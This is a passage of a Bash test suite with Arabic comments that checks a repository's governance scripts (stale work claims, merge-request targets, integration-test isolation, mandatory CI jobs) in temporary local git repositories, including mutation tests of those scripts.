  rc="$(_mb_run "$R")"; rm -rf "$R"; [[ "$rc" == 2 ]]
}
t "قياسٌ حيٌّ موجبٌ (protected=true) لا يُسقِطُ" pass mb_pos_protected

# وطلبُ قياسٍ حيٍّ مُلزِمٌ لطالبِه: ملفٌ مفقودٌ لا يُكافَأُ بتخطٍّ مُريحٍ.
mb_live_missing_file() {
  local R rc; R="$(_mb_repo)"
  rc="$( cd "$R" && WASLA_PROTECTION_JSON="$R/nope.json" bash scripts/checks/validate-merge-blocking.sh >/dev/null 2>&1; echo $? )"
  rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "طُلِبَ سؤالٌ حيٌّ وملفُّه مفقودٌ — يُرفَض لا يُهمَل" pass mb_live_missing_file

# وجوابُ خطأٍ من الواجهةِ يُسمَّى تعذُّرَ قياسٍ ويُسقِطُ — لا يُقرَأُ حمايةً.
mb_live_error_payload() {
  local R rc; R="$(_mb_repo)"
  printf '%s\n' '{"message":"Upgrade to GitHub Pro or make this repository public to enable this feature.","status":"403"}' > "$R/live.json"
  rc="$( cd "$R" && WASLA_PROTECTION_JSON="$R/live.json" bash scripts/checks/validate-merge-blocking.sh >/dev/null 2>&1; echo $? )"
  rm -rf "$R"; [[ "$rc" == 1 ]]
}
t "جوابُ 403 لا يُقرَأُ حمايةً بل تعذُّرَ قياسٍ" pass mb_live_error_payload

printf '\n\033[1m[هج] بياتُ الحجوزات — فرعٌ محذوفٌ وحجزٌ نشط (M0-16)\033[0m\n'

# هذه الحالاتُ **لا تستعمل git المشتركَ في $T**: الفحصُ يسأل `origin` عن وجودِ
# فرعٍ، فيُحتاج مستودعاً بعيداً حقيقيّاً (bare) ودفعاً وحذفاً. ولو أُضيف `origin`
# إلى $T لانقلب معنى `origin/main` عندَ بقيّةِ الحالات — فتمرُّ أو تفشل لسببٍ من
# صنعِ الحزمةِ لا من عيبٍ في البوّابة (عينُ ما عولِج في M0-12). فلكلِّ حالةٍ مسرحٌ معزول.
FRESH="$REPO_ROOT/scripts/checks/validate-claim-freshness.sh"

_fresh_stage() { # _fresh_stage <اسم> <أُضيف origin؟ 0|1> → يطبع مسارَ المسرح
  local name="$1" with_origin="$2"
  local S="/tmp/gov_fresh_$name"
  rm -rf "$S" "$S.origin"
  mkdir -p "$S/scripts/checks/lib" "$S/docs/16-progress"
  cp "$FRESH" "$S/scripts/checks/"
  # القارئُ المشتركُ يُنسَخُ معَهُ (M0-38): الحارسُ يعتمدُهُ، وغيابُهُ رفضٌ لا صمتٌ.
  cp "$REPO_ROOT/scripts/checks/lib/claims_rows.sh" "$S/scripts/checks/lib/"
  (
    cd "$S" || exit 1
    git init -q -b main; git config user.email t@t.t; git config user.name t
    printf 'seed\n' > seed.txt; git add -A >/dev/null; git commit -qm seed >/dev/null
    if (( with_origin )); then
      git init -q --bare "$S.origin"
      git remote add origin "$S.origin"
      git push -q origin main >/dev/null 2>&1
    fi
  )
  printf '%s' "$S"
}

_fresh_claims() { # _fresh_claims <مسرح> <فرعُ الحجزِ النشط> [فرعُ حجزٍ محرّر]
  local S="$1" active_branch="$2" released_branch="${3:-}"
  {
    printf '# حجوزاتُ عملٍ صناعيةٌ للاختبار\n\n## 2. الحجوزات النشطة\n\n'
    printf '| Claim ID | Work Item | Owner | Branch | Scope Paths | Started | Expires | Status |\n'
    printf '| --- | --- | --- | --- | --- | --- | --- | --- |\n'
    printf '| CLM-9001 | M0-99 | @t | %s | scripts/ | 2026-08-01 | 2026-12-31 | Active |\n' "$active_branch"
    printf '\n## 3. الحجوزات المحرّرة\n\n'
    printf '| Claim ID | Work Item | Owner | Branch | Released | سبب التحرير |\n'
    printf '| --- | --- | --- | --- | --- | --- |\n'
    [[ -n "$released_branch" ]] && printf '| CLM-9002 | M0-98 | @t | %s | 2026-08-02 | دُمج وحُذف الفرع |\n' "$released_branch"
  } > "$S/docs/16-progress/WORK_CLAIMS.md"
}

# (1) فرعٌ قائمٌ في origin → يمرُّ
fresh_live_branch() {
  local S; S="$(_fresh_stage live 1)"
  ( cd "$S" && git checkout -q -b feat/alive && git push -q origin feat/alive >/dev/null 2>&1 && git checkout -q main && git branch -qD feat/alive )
  _fresh_claims "$S" "feat/alive"
  ( cd "$S" && bash scripts/checks/validate-claim-freshness.sh )
}
t "يمرّ حجزاً نشطاً فرعُه قائم في origin" pass fresh_live_branch

# (2) فرعٌ دُفع ثمّ حُذف من origin والحجزُ لما يزل Active → يُرفَض
# (وهذا عينُ ما وقع حقيقةً في CLM-0002 · CLM-0008 · CLM-0009 · CLM-0010.)
fresh_deleted_branch() {
  local S; S="$(_fresh_stage dead 1)"
  ( cd "$S" && git checkout -q -b feat/dead && git push -q origin feat/dead >/dev/null 2>&1 \
      && git push -q origin --delete feat/dead >/dev/null 2>&1 \
      && git checkout -q main && git branch -qD feat/dead && git update-ref -d refs/remotes/origin/feat/dead )
  _fresh_claims "$S" "feat/dead"
  ( cd "$S" && bash scripts/checks/validate-claim-freshness.sh )
}
t "يرفض حجزاً نشطاً فرعُه محذوف" fail fresh_deleted_branch

# (3) وصفوفُ «المحرّرة» لا تُحتسب — وإلّا لرُفض كلُّ مستودعٍ إلى الأبد:
# كلُّ حجزٍ محرّرٍ فرعُه محذوفٌ بطبيعةِ الحال. (وهو الخطأُ الذي وقع في M0-12.)
fresh_ignores_released() {
  local S; S="$(_fresh_stage rel 1)"
  ( cd "$S" && git checkout -q -b feat/alive2 && git push -q origin feat/alive2 >/dev/null 2>&1 && git checkout -q main && git branch -qD feat/alive2 )
  _fresh_claims "$S" "feat/alive2" "feat/long-gone"
  ( cd "$S" && bash scripts/checks/validate-claim-freshness.sh )
}
t "يهمل صفوف «المحرّرة» ولا يرفضها" pass fresh_ignores_released

# (4) وعندَ الجهل **يُعلِن التخطّي ولا يدّعي النجاحَ الكامل**: لا origin ولا مرجعٌ
# محليّ. ولا يُرفَض الدفعُ لأنّ الجهلَ ليس دليلَ بيات. ويُشترط أمرانِ معاً:
# رمزُ خروجٍ 0، **ووجودُ إعلانِ التخطّي في المخرج** — وإلّا كان فحصاً يصمت عندَ الجهل.
fresh_declares_skip() {
  local S; S="$(_fresh_stage blind 0)"
  _fresh_claims "$S" "feat/unknowable"
  local out rc
  out="$( cd "$S" && bash scripts/checks/validate-claim-freshness.sh 2>&1 )"; rc=$?
  (( rc == 0 )) || { printf '%s\n' "$out"; echo "✗ رُفض الدفعُ على جهلٍ لا على دليلِ بيات"; return 1; }
  grep -q 'تخط' <<< "$out" || { printf '%s\n' "$out"; echo "✗ تُخطّي ولم يُعلِن التخطّي"; return 1; }
  grep -q 'جزئي' <<< "$out" || { printf '%s\n' "$out"; echo "✗ ادّعى نجاحاً كاملاً وهو لم يفحص"; return 1; }
  return 0
}
t "عند الجهل يُعلن التخطّي ولا يدّعي نجاحاً كاملاً" pass fresh_declares_skip

# (5) وغيابُ القارئِ المشتركِ **رفضٌ لا صمتٌ** (M0-38): مقيسٌ لا مُتخيَّلٌ — أوّلُ
# ربطٍ للقارئِ في هذا الحارسِ قلبَ حالتَي طفرةٍ قائمتَينِ إلى «pass» لأنَّ الاستيرادَ
# فشلَ في المسرحِ الصناعيِّ فصارتِ القائمةُ فارغةً و«لا حجوزاتٍ نشطةً» خضراءَ.
# فحارسٌ يُلغي نفسَهُ عندَ نقصِ ملفٍّ أخطرُ من حارسٍ غائبٍ: غيابُهُ يُرى، وإلغاؤُهُ لا.
fresh_missing_reader_fails_closed() {
  local S; S="$(_fresh_stage noreader 1)"
  ( cd "$S" && git checkout -q -b feat/alive3 && git push -q origin feat/alive3 >/dev/null 2>&1 && git checkout -q main && git branch -qD feat/alive3 )
  _fresh_claims "$S" "feat/alive3"
  rm -f "$S/scripts/checks/lib/claims_rows.sh"
  ( cd "$S" && bash scripts/checks/validate-claim-freshness.sh )
}
t "غيابُ القارئِ المشتركِ يُسقِطُ الحارسَ ولا يُخضِرُهُ (fail-closed)" fail fresh_missing_reader_fails_closed

printf '\n\033[1m[ز] هدفُ طلبِ الدمج — فرعٌ مدموجٌ أو محذوفٌ يُعلِق العمل (M0-17)\033[0m\n'

# مسرحٌ معزولٌ لكلِّ حالةٍ للسببِ عينِه المُعلَنِ في القسمِ [هج]: الفحصُ يسأل `origin`
# ويقارن أسلافاً، فلو أُضيف `origin` إلى $T لانقلب معنى `origin/main` عندَ بقيّةِ
# الحالات. ويُنزع متغيّرا CI من البيئةِ في كلِّ تشغيل، وإلّا لأفسدت وظيفةُ
# `governance-guard` حالةَ «لا هدفَ معلوم» — أي لفشلت الحزمةُ لسببٍ من صنعِ البيئةِ لا من عيب.
MRT_SRC="$REPO_ROOT/scripts/checks/validate-mr-target.sh"

_mrt_stage() { # _mrt_stage <اسم> <أُضيف origin؟ 0|1> [سكربتٌ بديل] → يطبع مسارَ المسرح
  local name="$1" with_origin="$2" script="${3:-$MRT_SRC}"
  local S="/tmp/gov_mrt_$name"
  rm -rf "$S" "$S.origin"
  mkdir -p "$S/scripts/checks"
  cp "$script" "$S/scripts/checks/validate-mr-target.sh"
  (
    cd "$S" || exit 1
    git init -q -b main; git config user.email t@t.t; git config user.name t
    printf 'seed\n' > seed.txt; git add -A >/dev/null; git commit -qm seed >/dev/null
    if (( with_origin )); then
      git init -q --bare "$S.origin"
      git remote add origin "$S.origin"
      git push -q origin main >/dev/null 2>&1
    fi
  )
  printf '%s' "$S"
}

_mrt() { # _mrt <مسرح> [وسائط...] — يُشغّل الفحصَ ببيئةٍ منزوعةِ متغيّراتِ CI
  local S="$1"; shift
  ( cd "$S" && env -u CI_MERGE_REQUEST_TARGET_BRANCH_NAME -u CI_DEFAULT_BRANCH \
      bash scripts/checks/validate-mr-target.sh "$@" )
}

# (1) الهدفُ هو الفرعُ الافتراضيُّ — الحالةُ السويّةُ وأكثرُها وقوعاً → يمرّ
mrt_default_target() { local S; S="$(_mrt_stage def 1)"; _mrt "$S" main main; }
t "يمرّ طلباً يستهدف الفرعَ الافتراضيّ" pass mrt_default_target

# (2) هدفٌ غيرُ افتراضيٍّ متقدّمٌ بالتزام — طلبٌ مكدّسٌ مشروعٌ → يمرّ (بتنبيه)
# مرجعٌ موجبٌ لازمٌ: لولاه لما دلّت السلبيّةُ بعده على شيء — فقد يكون الفحصُ
# يرفض كلّ هدفٍ غيرِ الافتراضيّ، وذلك تعطيلٌ للتكديسِ لا حراسةٌ للعمل.
mrt_stacked_ok() {
  local S; S="$(_mrt_stage stacked 1)"
  ( cd "$S" && git checkout -q -b feat/base && printf 'a\n' > a.txt && git add -A >/dev/null \
      && git commit -qm "التزامٌ ليس في main" >/dev/null && git push -q origin feat/base >/dev/null 2>&1 \
      && git checkout -q main )
  _mrt "$S" feat/base main
}
t "يمرّ هدفاً متقدّماً (طلبٌ مكدّسٌ مشروع)" pass mrt_stacked_ok

# (3) هدفٌ **مدموجٌ أصلاً** في الافتراضيّ → يُرفَض. وهذا عينُ ما وقع في MR !96:
# دُمج !95 إلى main أوّلاً، ثمّ دُمج !96 إلى فرعِ !95 بعدَه — فبقي عملُ M0-16 خارجَ main.
mrt_merged_target() {
  local S; S="$(_mrt_stage merged 1)"
  ( cd "$S" && git checkout -q -b chore/closeout && printf 'c\n' > c.txt && git add -A >/dev/null \
      && git commit -qm "عملُ فرعِ الإقفال" >/dev/null && git push -q origin chore/closeout >/dev/null 2>&1 \
      && git checkout -q main && git merge -q --no-ff -m "دمجُ الهدفِ في main" chore/closeout >/dev/null \
      && git push -q origin main >/dev/null 2>&1 )
  _mrt "$S" chore/closeout main
}
t "يرفض هدفاً مدموجاً أصلاً في الافتراضيّ" fail mrt_merged_target

# (4) هدفٌ **محذوفٌ** من المستودع → يُرفَض: لا فرعَ يُدمج إليه.
mrt_deleted_target() {
  local S; S="$(_mrt_stage gone 1)"
  ( cd "$S" && git checkout -q -b chore/gone && printf 'g\n' > g.txt && git add -A >/dev/null \
      && git commit -qm g >/dev/null && git push -q origin chore/gone >/dev/null 2>&1 \
      && git push -q origin --delete chore/gone >/dev/null 2>&1 \
      && git checkout -q main && git branch -qD chore/gone \
      && git update-ref -d refs/remotes/origin/chore/gone 2>/dev/null; true )
  _mrt "$S" chore/gone main
}
t "يرفض هدفاً محذوفاً من المستودع" fail mrt_deleted_target

# (5) لا موضوعَ للحكم (لا وسيطٌ ولا متغيّرُ CI) → «لا ينطبق» ولا يدّعي جزئيّةً.
# والتفريقُ مقصودٌ: لو قيل «جزئي» هنا لصار كلُّ خطٍّ على main يُعلِن نقصاً لا وجودَ له.
mrt_not_applicable() {
  local S out rc; S="$(_mrt_stage na 1)"
  out="$(_mrt "$S" 2>&1)"; rc=$?
  (( rc == 0 )) || { printf '%s\n' "$out"; echo "✗ رُفض الدفعُ ولا طلبَ دمجٍ أصلاً"; return 1; }
  grep -q 'لا ينطبق' <<< "$out" || { printf '%s\n' "$out"; echo "✗ لم يُعلِن «لا ينطبق»"; return 1; }
  grep -q 'جزئي' <<< "$out" && { printf '%s\n' "$out"; echo "✗ خلط عدمَ الانطباقِ بالجهلِ فأعلن نقصاً لا وجودَ له"; return 1; }
  return 0
}
t "بلا طلبٍ يقول «لا ينطبق» ولا يدّعي جزئيّة" pass mrt_not_applicable

# (6) وعندَ الجهل (هدفٌ معلومُ الاسمِ ولا مرجعٌ ولا وصولَ إلى origin) → تخطٍّ
# مُعلَنٌ بوسمِ «جزئي»، ولا يُرفَض الدفعُ لأنّ الجهلَ ليس دليلَ عَلَق.
mrt_declares_skip() {
  local S out rc; S="$(_mrt_stage blind 0)"
  out="$(_mrt "$S" feat/unknowable main 2>&1)"; rc=$?
  (( rc == 0 )) || { printf '%s\n' "$out"; echo "✗ رُفض على جهلٍ لا على دليل"; return 1; }
  grep -q 'تخط' <<< "$out" || { printf '%s\n' "$out"; echo "✗ تُخطّي ولم يُعلِن التخطّي"; return 1; }
  grep -q 'جزئي' <<< "$out" || { printf '%s\n' "$out"; echo "✗ ادّعى نجاحاً كاملاً وهو لم يفحص"; return 1; }
  return 0
}
t "عند الجهل يُعلن التخطّي ويوسمُه جزئيّاً" pass mrt_declares_skip

# ── اختباراتُ طفرةٍ: كلُّ حالةٍ يجب أن تكشف عيباً يُسقِطُها وحدَها ───────────
# حالةٌ تمرّ ولا تكشف عيباً ليست حراسةً بل زينةٌ. وكلُّ طفرةٍ تُسقِط **ما تقصده
# وحدَه** — فلو أسقطت أكثرَ لدلّ ذلك على حالاتٍ متداخلةٍ لا على دقّة.
_mrt_mutant() { # _mrt_mutant <python-expr-ملف> → يطبع مسارَ نسخةٍ مُطفَرة
  local tag="$1" old="$2" new="$3"
  local M="/tmp/gov_mrt_mutant_$tag.sh"
  python3 - "$MRT_SRC" "$M" "$old" "$new" <<'PY'
import sys
src,dst,old,new = sys.argv[1:5]
s = open(src, encoding='utf-8').read()
assert old in s, "لم أجد الموضعَ المقصودَ للطفرة: " + old
open(dst,'w',encoding='utf-8').write(s.replace(old,new,1))
PY
  printf '%s' "$M"
}

# طفرة 1: تحييدُ حكمِ «مدموجٌ أصلاً» — يجب أن تسقط الحالةُ (3) وحدَها.
mrt_mutation_merged() {
  local M rc=0; M="$(_mrt_mutant merged \
    'if git merge-base --is-ancestor "$T_SHA" "$D_SHA" 2>/dev/null; then' \
    'if false; then')"
  local S; S="$(_mrt_stage mut_merged 1 "$M")"
  ( cd "$S" && git checkout -q -b chore/closeout && printf 'c\n' > c.txt && git add -A >/dev/null \
      && git commit -qm c >/dev/null && git push -q origin chore/closeout >/dev/null 2>&1 \
      && git checkout -q main && git merge -q --no-ff -m m chore/closeout >/dev/null \
      && git push -q origin main >/dev/null 2>&1 )
  _mrt "$S" chore/closeout main >/dev/null 2>&1 && rc=1   # مرّ وكان يجب أن يُرفَض
  (( rc == 1 ))
}
t "حالةُ «الهدفُ مدموج» تكشف فعلاً (اختبارُ طفرة)" pass mrt_mutation_merged

# طفرة 2: تحييدُ رفضِ الهدفِ المحذوف — يجب أن تسقط الحالةُ (4) وحدَها.
mrt_mutation_deleted() {
  local M rc=0; M="$(_mrt_mutant deleted 'if (( T_RC == 2 )); then' 'if false; then')"
  local S; S="$(_mrt_stage mut_gone 1 "$M")"
  ( cd "$S" && git checkout -q -b chore/gone && printf 'g\n' > g.txt && git add -A >/dev/null \
      && git commit -qm g >/dev/null && git push -q origin chore/gone >/dev/null 2>&1 \
      && git push -q origin --delete chore/gone >/dev/null 2>&1 \
      && git checkout -q main && git branch -qD chore/gone \
      && git update-ref -d refs/remotes/origin/chore/gone 2>/dev/null; true )
  _mrt "$S" chore/gone main >/dev/null 2>&1 && rc=1
  (( rc == 1 ))
}
t "حالةُ «الهدفُ محذوف» تكشف فعلاً (اختبارُ طفرة)" pass mrt_mutation_deleted

# طفرة 3: خلطُ «لا ينطبق» بالجهلِ — يجب أن تسقط الحالةُ (5) وحدَها.
mrt_mutation_conflate() {
  local M rc=0; M="$(_mrt_mutant conflate \
    'not_applicable "ليس سياقَ طلبِ دمج' \
    'skip "ليس سياقَ طلبِ دمج')"
  local S out; S="$(_mrt_stage mut_na 1 "$M")"
  out="$(_mrt "$S" 2>&1)"
  grep -q 'جزئي' <<< "$out" && rc=1   # أعلن نقصاً لا وجودَ له
  (( rc == 1 ))
}
t "حالةُ تمييزِ «لا ينطبق» من الجهلِ تكشف فعلاً (اختبارُ طفرة)" pass mrt_mutation_conflate

printf '\n\033[1m[ح] عزلُ DDL في اختباراتِ التكامل (M0-03)\033[0m\n'
# الحارسُ يقرأ **إعداداتَ** الخدماتِ من القرص، فتُبنى له خدماتٌ صناعيّةٌ في /tmp
# ولا يُشوَّه إعدادُ خدمةٍ حقيقيّةٍ أبداً: تشويهُ الحقيقيِّ يجعل الحالةَ تكذب متى
# أُصلحت الخدمةُ أو أُعيدت تسميتُها — وهو عينُ الخلل الذي عولج في M0-12.
ISO_SRC="$REPO_ROOT/scripts/checks/validate-integration-isolation.sh"

_iso_stage() { # _iso_stage <tag> <عددُ الملفّات> <نمطُ الإعداد> [استثناءٌ افتراضيّ:1|0] → يطبع مسارَ مجلَّدِ خدمات
  local tag="$1" nfiles="$2" mode="$3" excl="${4:-1}"
  local S="/tmp/gov_iso_$tag"
  rm -rf "$S"; mkdir -p "$S/svc/src/__tests__"
  local i
  for (( i = 1; i <= nfiles; i++ )); do
    printf 'import { it } from "vitest";\nit("x", () => {});\n' > "$S/svc/src/__tests__/f$i.integration.test.ts"
  done
  if (( excl )); then
    printf 'export default { test: { exclude: ["**/__tests__/*.{integration,e2e}.test.ts"] } };\n' \
      > "$S/svc/vitest.config.ts"
  else
    printf 'export default { test: { exclude: ["**/node_modules/**"] } };\n' > "$S/svc/vitest.config.ts"
  fi
  case "$mode" in
    serial) printf 'export default { test: { fileParallelism: false } };\n' > "$S/svc/vitest.integration.config.ts" ;;
    loose)  printf 'export default { test: { include: ["src/__tests__/*.integration.test.ts"] } };\n' > "$S/svc/vitest.integration.config.ts" ;;
    perworker) printf '// GOV-ISOLATION: schema-per-worker\nexport default { test: {} };\n' > "$S/svc/vitest.integration.config.ts" ;;
    none)   : ;;   # لا إعدادَ تكاملٍ أصلاً
  esac
  printf '%s' "$S"
}

_iso() { # _iso <مجلَّدُ الخدمات> [سكربتٌ بديلٌ مُطفَّر]
  local dir="$1" script="${2:-$ISO_SRC}"
  ( cd "$REPO_ROOT" && bash "$script" "$dir" )
}

# (1) مرجعٌ موجبٌ — المستودعُ الحقيقيُّ نفسُه يجب أن يمرّ. ولولا هذه الحالةُ لما
# دلّت السلبيّاتُ بعدها على شيء: حارسٌ يرفض كلَّ شيءٍ «يكشف» كلَّ عيبٍ وكلَّ سليم.
t "يمرّ على خدماتِ المستودعِ الحقيقيّةِ كما هي" pass _iso "$REPO_ROOT/services"

# (2) ملفّانِ يُسقطان الجداولَ وإعدادٌ بلا تسلسل → يُرفَض. وهذه حالةُ identity
# قبلَ M0-03 حرفاً بحرف: فشلت حزمتُها 10/10 بأربعةِ عوامل على Postgres حقيقيّة.
iso_loose() { _iso "$(_iso_stage loose 2 loose)"; }
t "يرفض إعدادَ تكاملٍ بلا fileParallelism وله ملفّان" fail iso_loose

# (3) ملفّانِ ولا إعدادَ تكاملٍ أصلاً → يُرفَض: الغيابُ ليس عزلاً.
iso_missing() { _iso "$(_iso_stage missing 2 none)"; }
t "يرفض غيابَ إعدادِ التكاملِ مع ملفَّين" fail iso_missing

# (4) ملفٌّ واحدٌ بلا تسلسل → يمرّ، ويقول ذلك صريحاً. والتفريقُ مقصود: لو طُولب
# صاحبُ الملفِّ الواحدِ بالتسلسلِ لصار الحارسُ يفرض طقساً لا يمنع سباقاً.
iso_single() {
  local out rc; out="$(_iso "$(_iso_stage single 1 loose)" 2>&1)"; rc=$?
  (( rc == 0 )) || { printf '%s\n' "$out"; echo "✗ رُفض ملفٌّ واحدٌ لا يُسابق نفسَه"; return 1; }
  grep -q 'لا يُطالَب بالتسلسل' <<< "$out" || { printf '%s\n' "$out"; echo "✗ مرّ بلا بيانِ سببِ المرور"; return 1; }
  return 0
}
t "يمرّ ملفّاً واحداً ويُعلن أنّه لا يُسابق نفسَه" pass iso_single

# (5) البديلُ الذي أجازته الخارطةُ (مخطّطٌ لكلِّ عامل) بوسمٍ مُعلَنٍ → يمرّ.
iso_perworker() {
  local out rc; out="$(_iso "$(_iso_stage perworker 3 perworker)" 2>&1)"; rc=$?
  (( rc == 0 )) || { printf '%s\n' "$out"; echo "✗ رفض بديلاً أجازته خارطةُ الطريق"; return 1; }
  grep -q 'لكلِّ عامل' <<< "$out" || { printf '%s\n' "$out"; echo "✗ لم يُعلِن أنّ العزلَ بالبديل"; return 1; }
  return 0
}
t "يقبل «schema-per-worker» بوسمٍ مُعلَنٍ بدلَ التسلسل" pass iso_perworker

# (6) البابُ الثاني: إعدادٌ افتراضيٌّ لا يستثني ملفّاتِ التكاملِ → يُرفَض حتّى لو
# كان إعدادُ التكاملِ متسلسلاً؛ إذ تجري الملفّاتُ في «pnpm -r test» بتوازٍ كامل.
iso_default_leak() { _iso "$(_iso_stage leak 2 serial 0)"; }
t "يرفض إعداداً افتراضيّاً لا يستثني ملفّاتِ التكامل" fail iso_default_leak

# ── اختباراتُ طفرةٍ: ثلاثُ طفراتٍ قُطريّةٌ، كلٌّ تُسقط حالتَها وحدَها ─────────
_iso_mutant() { # _iso_mutant <tag> <القديم> <الجديد> → مسارُ نسخةٍ مُطفَّرة
  local tag="$1" old="$2" new="$3"
  local M="/tmp/gov_iso_mutant_$tag.sh"
  python3 - "$ISO_SRC" "$M" "$old" "$new" <<'PY'
import sys
src, dst, old, new = sys.argv[1:5]
s = open(src, encoding='utf-8').read()
assert old in s, "لم أجد الموضعَ المقصودَ للطفرة: " + old
open(dst, 'w', encoding='utf-8').write(s.replace(old, new, 1))
PY
  printf '%s' "$M"
}

# طفرة 1: قبولُ أيِّ إعدادِ تكاملٍ — يجب أن تسقط الحالةُ (2) وحدَها.
iso_mutation_serial() {
  local M rc=0; M="$(_iso_mutant serial \
    "if grep -Eq 'fileParallelism:[[:space:]]*false' \"\$icfg\"; then" \
    'if true; then')"
  _iso "$(_iso_stage mut_serial 2 loose)" "$M" >/dev/null 2>&1 && rc=1
  (( rc == 1 ))
}
t "حالةُ «بلا تسلسل» تكشف فعلاً (اختبارُ طفرة)" pass iso_mutation_serial

# طفرة 2: تحييدُ حراسةِ البابِ الثاني — يجب أن تسقط الحالةُ (6) وحدَها.
iso_mutation_default() {
  local M rc=0; M="$(_iso_mutant default \
    "if [[ -f \"\$dcfg\" ]] && ! grep -q 'integration,e2e\\|\\.integration\\.test\\.ts' \"\$dcfg\"; then" \
    'if false; then')"
  _iso "$(_iso_stage mut_leak 2 serial 0)" "$M" >/dev/null 2>&1 && rc=1
  (( rc == 1 ))
}
t "حالةُ «الإعدادُ الافتراضيُّ يُسرّب» تكشف فعلاً (اختبارُ طفرة)" pass iso_mutation_default

# طفرة 3: مطالبةُ الملفِّ الواحدِ بالتسلسل — يجب أن تسقط الحالةُ (4) وحدَها.
iso_mutation_single() {
  local M rc=0; M="$(_iso_mutant single 'if (( count < 2 )); then' 'if (( count < 1 )); then')"
  _iso "$(_iso_stage mut_single 1 loose)" "$M" >/dev/null 2>&1 || rc=1
  (( rc == 1 ))
}
t "حدُّ «ملفٌّ واحدٌ لا يُسابق نفسَه» مقصودٌ لا عرَضٌ (اختبارُ طفرة)" pass iso_mutation_single

printf '\n\033[1m[ط] الأمرُ الموحَّدُ وCI مانعٌ لا مُجمِّل (M0-04)\033[0m\n'
# الحارسُ يقرأ `.gitlab-ci.yml` و`VERIFY_COMMAND.md` و`scripts/`، فتُبنى له **جذورٌ
# صناعيّةٌ** في /tmp ولا يُشوَّه ملفٌّ حقيقيٌّ أبداً: تشويهُ الحقيقيِّ يجعل الحالةَ
# تكذب متى أُصلح الملفُّ أو أُعيدت تسميةُ وظيفةٍ (سابقةُ M0-12).
CIM_SRC="$REPO_ROOT/scripts/checks/validate-ci-mandatory.sh"
RS_SRC="$REPO_ROOT/scripts/checks/validate-repo-structure.sh"

_ci_stage() { # _ci_stage <tag> <نمط> → يطبع مسارَ جذرٍ صناعيّ
  local tag="$1" mode="$2"
  local R="/tmp/gov_ci_$tag"
  rm -rf "$R"; mkdir -p "$R/docs/00-rules" "$R/scripts/checks/lib" "$R/.github/workflows"
  # سكربتاتُ الفحصِ الحقيقيّةُ تُنسَخ (القائمةُ منها يقرؤها البابُ 4)، والوثيقةُ كذلك.
  cp "$REPO_ROOT"/scripts/checks/*.sh "$R/scripts/checks/" 2>/dev/null
  cp "$REPO_ROOT"/scripts/checks/lib/* "$R/scripts/checks/lib/" 2>/dev/null
  cp "$REPO_ROOT/docs/00-rules/VERIFY_COMMAND.md" "$R/docs/00-rules/"
  cp "$REPO_ROOT/scripts/verify.sh" "$R/scripts/verify.sh"
  # خطُّ CI صناعيٌّ صغيرٌ: وظيفةٌ تستدعي الأمرَ الموحَّد، وأخرى إرشاديّةٌ مُعلَنة.
  cat > "$R/.gitlab-ci.yml" <<'YAML'
stages:
  - validate

verify:
  stage: validate
  script:
    - bash scripts/verify.sh

markdown-lint:
  stage: validate
  allow_failure: true
  script:
    - echo lint
YAML
  # ومصدرٌ حيٌّ صناعيٌّ بجانبِه (M0-22C): الحارسُ يقيسُ **الملفَّين**، فجذرٌ بلا
  # `ci.yml` يسقطُ لغيابِ ملفٍّ لا لعيبٍ فيه — وذلك يُفسِدُ دلالةَ كلِّ حالةٍ بعدَه.
  cat > "$R/.github/workflows/ci.yml" <<'YAML'
name: ci

on:
  push:
    branches: [main]

jobs:
  verify:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
      - name: verify.sh
        run: bash scripts/verify.sh
      - name: upload
        if: always()
        run: echo upload

  markdown-lint:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    continue-on-error: true
    steps:
      - run: echo lint
YAML
  case "$mode" in
    ok) : ;;
    gh_no_verify)   # البابُ 1 على المصدرِ الحيِّ: لا وظيفةَ تستدعي الأمرَ الموحَّد
      sed -i 's|bash scripts/verify.sh|echo skipped|' "$R/.github/workflows/ci.yml" ;;
    gh_verify_soft) # البابُ 1: تستدعيه وظيفةٌ مُقنَّعةٌ بـcontinue-on-error
      sed -i 's|^  verify:\n|&|' "$R/.github/workflows/ci.yml"
      python3 - "$R/.github/workflows/ci.yml" <<'PYX'
import sys
p = sys.argv[1]
t = open(p, encoding="utf-8").read()
t = t.replace("  verify:\n    runs-on: ubuntu-24.04\n",
              "  verify:\n    runs-on: ubuntu-24.04\n    continue-on-error: true\n", 1)
open(p, "w", encoding="utf-8").write(t)
PYX
      ;;
    gh_verify_if)   # البابُ 1: تستدعيه وظيفةٌ لا تعملُ إلّا بشرطٍ — ليست مانعةً
      python3 - "$R/.github/workflows/ci.yml" <<'PYX'
import sys
p = sys.argv[1]
t = open(p, encoding="utf-8").read()
t = t.replace("  verify:\n    runs-on: ubuntu-24.04\n",
              "  verify:\n    runs-on: ubuntu-24.04\n    if: github.ref == 'refs/heads/main'\n", 1)
open(p, "w", encoding="utf-8").write(t)
PYX
      ;;
    gh_inline_list) # البابُ 2 على المصدرِ الحيِّ: قائمةُ إلزامٍ مضمَّنةٌ في YAML
      printf '\n  repo-structure:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 15\n    steps:\n      - run: for f in README.md CODEOWNERS; do test -f "$f"; done\n' \
        >> "$R/.github/workflows/ci.yml" ;;
    gh_undeclared_af) # البابُ 3 على المصدرِ الحيِّ: تقنيعٌ غيرُ مُعلَنٍ في §4
      printf '\n  flaky-job:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 15\n    continue-on-error: true\n    steps:\n      - run: echo maybe\n' \
        >> "$R/.github/workflows/ci.yml" ;;
    gh_no_timeout)  # البابُ 5: وظيفةٌ حيّةٌ بلا timeout-minutes صريحٍ
      sed -i '/timeout-minutes: 15/d' "$R/.github/workflows/ci.yml" ;;
    gh_undeclared_step_af) # البابُ 3: التقنيعُ في **خطوةٍ** لا في الوظيفة
      printf '\n  sneaky-job:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 15\n    steps:\n      - run: echo a\n        continue-on-error: true\n' \
        >> "$R/.github/workflows/ci.yml" ;;
    gh_no_jobs)     # ملفٌّ حيٌّ بلا وظائفَ → سقوطٌ صريحٌ لا مرورٌ بقائمةٍ فارغة
      printf 'name: ci\non:\n  push:\n    branches: [main]\n' > "$R/.github/workflows/ci.yml" ;;
    no_verify)      # البابُ 1: لا وظيفةَ تستدعي الأمرَ الموحَّد
      sed -i 's|bash scripts/verify.sh|echo skipped|' "$R/.gitlab-ci.yml" ;;
    verify_soft)    # البابُ 1: تستدعيه لكنّها لا تُسقِط
